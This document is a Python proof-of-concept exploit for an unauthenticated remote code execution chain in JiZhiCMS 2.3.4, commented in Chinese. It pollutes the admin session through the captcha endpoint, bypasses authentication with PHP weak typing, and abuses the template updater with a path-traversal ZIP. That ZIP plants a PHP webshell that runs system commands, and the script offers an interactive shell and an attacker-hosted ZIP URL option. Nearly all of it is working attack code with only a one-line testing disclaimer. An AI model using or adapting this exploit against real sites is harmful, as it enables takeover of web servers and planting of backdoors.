#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JiZhiCMS (极致CMS) v2.3.4 未授权 RCE 漏洞 PoC (POST版本)
=================================================

漏洞链:
  1. 验证码接口污染 $_SESSION['admin']        (app/admin/c/LoginController.php::vercode)
  2. PHP 7 字符串偏移 + 弱类型绕过后台鉴权    (app/admin/c/CommonController.php::_init)
  3. 后台模板更新从任意 URL 下载 ZIP          (app/admin/c/TemplateController.php::update)
  4. ZIP 解压未过滤路径(PHP/../) 写入 Web 根目录 -> RCE

用法:
  python3 poc_jizhicms_rce.py -u http://172.20.1.204
  python3 poc_jizhicms_rce.py -u http://172.20.1.204 --zip-url http://attacker/x.zip
  python3 poc_jizhicms_rce.py -u http://172.20.1.204 --cmd "id"

仅供授权安全测试使用。
"""

import argparse
import io
import random
import re
import string
import sys
import time
import zipfile

import requests

# 忽略自签名证书告警
try:
    requests.packages.urllib3.disable_warnings()
except Exception:
    pass

# 默认webshell: 支持POST和GET两种方式传递命令
WEBSHELL_TMPL = """<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $cmd = isset($_POST['cmd']) ? $_POST['cmd'] : '';
} else {
    $cmd = isset($_GET['cmd']) ? $_GET['cmd'] : '';
}
if (!empty($cmd)) {
    echo 'JZ_PWNED:';
    system($cmd);
}
?>"""

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"


def log(msg, level="[*]"):
    print("[%s] %s" % (level, msg))


def build_zip(webshell_name, payload):
    """构造带路径穿越的恶意ZIP，内部条目名为 ../<webshell_name>"""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        # 条目名以 ../ 开头，解压时从 static/ 穿越到 Web 根目录
        zf.writestr("../" + webshell_name, payload)
    return buf.getvalue()


def rand_name(prefix="jz"):
    return "%s_%d_%d" % (prefix, int(time.time()), random.randint(1000, 9999))


def upload_zip(session, target, zip_bytes):
    """通过前台上传接口上传恶意ZIP，返回其完整URL。失败返回None。"""
    url = target.rstrip("/") + "/index.php/Common/uploads"
    files = {"file": ("tpl.zip", zip_bytes, "application/zip")}
    try:
        r = session.post(url, files=files, timeout=30, verify=False,
                         headers={"User-Agent": UA})
    except Exception as e:
        log("前台上传请求失败: %s" % e, "[!]")
        return None
    try:
        j = r.json()
    except Exception:
        log("上传接口返回非JSON: %s" % r.text[:200], "[!]")
        return None

    if j.get("code") != 0:
        log("前台上传失败(code=%s): %s" % (j.get("code"), j.get("msg", j.get("error", ""))), "[!]")
        return None

    path = j.get("url")
    if not path:
        log("上传返回缺少url字段", "[!]")
        return None
    full = target.rstrip("/") + path
    log("ZIP已上传: %s" % full, "[+]")
    return full


def try_pollute(session, target):
    """向vercode接口请求name=admin，污染$_SESSION['admin']为随机md5(md5(code))。"""
    url = target.rstrip("/") + "/index.php/admins/Login/vercode"
    params = {"name": "admin", "n": 4, "w": 1, "h": 1}
    try:
        session.get(url, params=params, timeout=30, verify=False,
                    headers={"User-Agent": UA})
    except Exception as e:
        log("vercode请求失败: %s" % e, "[!]")


def check_bypass(session, target):
    """用prepare-download探测是否已绕过鉴权。返回True/False。"""
    url = target.rstrip("/") + "/index.php/admins/Template/update"
    params = {
        "template": "default",
        "action": "prepare-download",
        "download_url": "http://127.0.0.1/notfound.zip",
        "ajax": 1,
    }
    try:
        r = session.get(url, params=params, timeout=30, verify=False,
                        headers={"User-Agent": UA})
    except Exception:
        return False
    txt = r.text
    # 绕过成功时返回 {"code":0,...}; 失败时会被重定向到登录页或返回code!=0
    return '"code":0' in txt


def exploit(session, target, zip_url, webshell_name, cmd):
    base = target.rstrip("/") + "/index.php/admins/Template/update"
    common = {"template": "default", "ajax": 1}

    # 1. start-download: 下载恶意ZIP到 cache/update_.zip
    p = dict(common)
    p["action"] = "start-download"
    p["download_url"] = zip_url
    r = session.get(base, params=p, timeout=60, verify=False, headers={"User-Agent": UA})
    log("start-download -> %s" % r.text[:200], "[*]")

    # 2. file-upzip: 解压(路径穿越写入Web根目录)
    p = dict(common)
    p["action"] = "file-upzip"
    p["download_url"] = zip_url
    r = session.get(base, params=p, timeout=60, verify=False, headers={"User-Agent": UA})
    log("file-upzip   -> %s" % r.text[:200], "[*]")

    # 3. 校验webshell - 使用POST方法传递命令
    shell_url = target.rstrip("/") + "/" + webshell_name
    try:
        # 使用POST请求
        r = session.post(shell_url, data={"cmd": cmd}, timeout=30, verify=False,
                         headers={"User-Agent": UA})
    except Exception as e:
        log("WebShell访问失败: %s" % e, "[!]")
        return False
    body = r.text
    if "JZ_PWNED:" in body:
        log("RCE成功! 执行'%s'返回:" % cmd, "[+]")
        print("-" * 60)
        print(body.split("JZ_PWNED:", 1)[-1].strip())
        print("-" * 60)
        log("WebShell: %s (POST: cmd=<command>)" % shell_url, "[+]")
        log("也支持GET: %s?cmd=<command>" % shell_url, "[+]")
        return True
    else:
        log("WebShell未生效，原始响应: %s" % body[:200], "[!]")
        return False


def interactive_shell(session, shell_url):
    """交互式shell模式"""
    log("进入交互式Shell模式 (输入'exit'退出)", "[+]")
    print("=" * 60)
    while True:
        try:
            cmd = input("Shell> ").strip()
            if cmd.lower() in ('exit', 'quit', 'q'):
                log("退出交互模式", "[*]")
                break
            if not cmd:
                continue
            
            # 使用POST发送命令
            r = session.post(shell_url, data={"cmd": cmd}, timeout=30, verify=False,
                             headers={"User-Agent": UA})
            body = r.text
            if "JZ_PWNED:" in body:
                result = body.split("JZ_PWNED:", 1)[-1].strip()
                if result:
                    print(result)
                else:
                    print("[命令执行成功，无输出]")
            else:
                print("[!] 命令执行失败或响应异常")
                log("响应: %s" % body[:200], "[!]")
        except KeyboardInterrupt:
            print("\n[!] 按Ctrl+D或输入exit退出")
        except Exception as e:
            log("执行命令失败: %s" % e, "[!]")


def main():
    ap = argparse.ArgumentParser(description="JiZhiCMS 2.3.4 未授权RCE PoC (POST版本)")
    ap.add_argument("-u", "--url", required=True, help="目标站点根URL, 如 http://172.20.1.204")
    ap.add_argument("--zip-url", default=None, help="外部托管的恶意ZIP完整URL(默认走前台自上传)")
    ap.add_argument("--cmd", default="id", help="验证执行的命令")
    ap.add_argument("--max-tries", type=int, default=200, help="污染session最大尝试次数")
    ap.add_argument("--interactive", "-i", action="store_true", help="成功getshell后进入交互式shell模式")
    args = ap.parse_args()

    target = args.url.rstrip("/")
    sess = requests.Session()

    webshell_name = rand_name() + ".php"
    log("目标: %s" % target)
    log("WebShell文件名: %s" % webshell_name)

    # 构造恶意ZIP
    payload = WEBSHELL_TMPL
    zip_bytes = build_zip(webshell_name, payload)
    log("恶意ZIP已生成(条目: ../%s)" % webshell_name, "[+]")

    # 获取ZIP下载地址: 优先外部URL, 否则前台自上传
    zip_url = args.zip_url
    if not zip_url:
        log("尝试前台自上传恶意ZIP ...", "[*]")
        zip_url = upload_zip(sess, target, zip_bytes)
        if not zip_url:
            log("前台上传不可用, 请用--zip-url指定外部ZIP地址后重试", "[!]")
            sys.exit(1)

    # 污染session并绕过鉴权
    log("开始污染$_SESSION['admin']并探测绕过(期望~16次)...", "[*]")
    bypassed = False
    for i in range(1, args.max_tries + 1):
        try_pollute(sess, target)
        if check_bypass(sess, target):
            log("第%d次尝试后鉴权绕过成功" % i, "[+]")
            bypassed = True
            break
        if i % 20 == 0:
            log("已尝试%d次..." % i, "[*]")

    if not bypassed:
        log("未能在%d次内绕过鉴权(可能非PHP7或已打补丁)" % args.max_tries, "[!]")
        sys.exit(1)

    # 触发下载 + 解压, 落地webshell
    log("触发模板更新下载并解压...", "[*]")
    if exploit(sess, target, zip_url, webshell_name, args.cmd):
        if args.interactive:
            interactive_shell(sess, target.rstrip("/") + "/" + webshell_name)
        sys.exit(0)
    else:
        sys.exit(1)


if __name__ == "__main__":
    main()